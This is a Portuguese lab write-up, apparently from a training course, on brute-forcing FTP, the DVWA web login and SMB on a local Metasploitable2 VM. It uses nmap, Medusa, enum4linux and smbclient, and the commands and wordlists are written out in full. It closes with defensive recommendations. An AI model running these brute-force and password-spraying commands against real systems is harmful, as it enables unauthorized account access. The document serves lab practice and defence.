# Dio-Lab Ataque de força bruta com Medusa no Kali Linux contra o Metasploitable

  Primeiramente houve a instalação do Kali-Linux e do Metasploitable2 dentro da Oracle Virtual Box e a alteração de configuração de ambas as máquinas virtuais na rede "Placa exclusiva de hospedeiro (Host-Only)"
  Dentro do metasploitable só foi enviado um comando. "ip a" para obter o ip da máquina = 192.168.56.101
 
  Durante o projeto foram criadas 4 listas para serem rodadas no Kali usando o Medusa:

## USUÁRIOS:
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```

## SENHAS:
```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

  Foram usados os seguintes comandos para efetuar os ataques.

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
- -p para especificar as portas que iam ser checadas. 
- -sV para identificar a versão dos serviços

## FTP:
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
- -h para indicar o host
- -U para indicar a wordlist para usuarios
- -P para indicar a wordlist para senhas
- -M para indicar o modulo utilizado 
- -t para indicar a quantidade de threads simultaneas
- [SUCCESS] apresentado no resultado mostrava qual dos usuários e senhas passou no test.

## LOGINWEB:
  Primeiramente houve o acesso à página da web com: "192.168.56.101/dvwa/login.php" depois F12 para abrir a janela de dev do website, um teste aleatório de usuário e senha para obter informações que foram encontradas  clicando duas vezes no POST login.php e dentro do post na aba PAYLOAD dentro de NETWORK.
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username:^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```
- -m usado para o corpo da requisição, o último indicando para o Medusa que 'Login failed' significa que não passou no teste.

## SMB:
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
  enum4linux é o comando usado para fazer a enumeração.
  - -a ativa todas as técnicas possíveis de enumeração
  - tee seguido do nome de um arquivo.txt grava a saída do comando enquanto exibe no terminal.
```bash
less enum4_output.txt
```
 Permite explorar o arquivo gerado pelo ultimo comando, q sai do arquivo.

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
- -T define a quantidade máxima de hosts em paralelo. Muito importante para fazer em testes reais fora de ambiente controlado.
- [ACCOUNT FOUND] Confirma que o ataque foi bem sucedido e indica qual o nível de permissões a conta possui.

```bash
smbclient -L //192.168.56.101 -U msfadmin
Password for [WORKGROUP\msfadmin]: msfadmin
```
  Para testar se o login encontrado estava com acesso ao client SMB

 ## Conclusões
   Os testes mostraram que conhecimento simples é suficiente para invadir máquinas que não possuem um sistema de segurança atual, com falhas básicas como utilização de senhas simples. Ideal orientar usuários para a troca de senha mais forte, ter uma autenticação multifator ou utilizar autenticação federada quando em websites, realizar auditorias, realizar updates nos serviços utilizados e desligar os serviços que não estão sendo utilizados para evitar portas abertas, bloqueio de IP, etc.
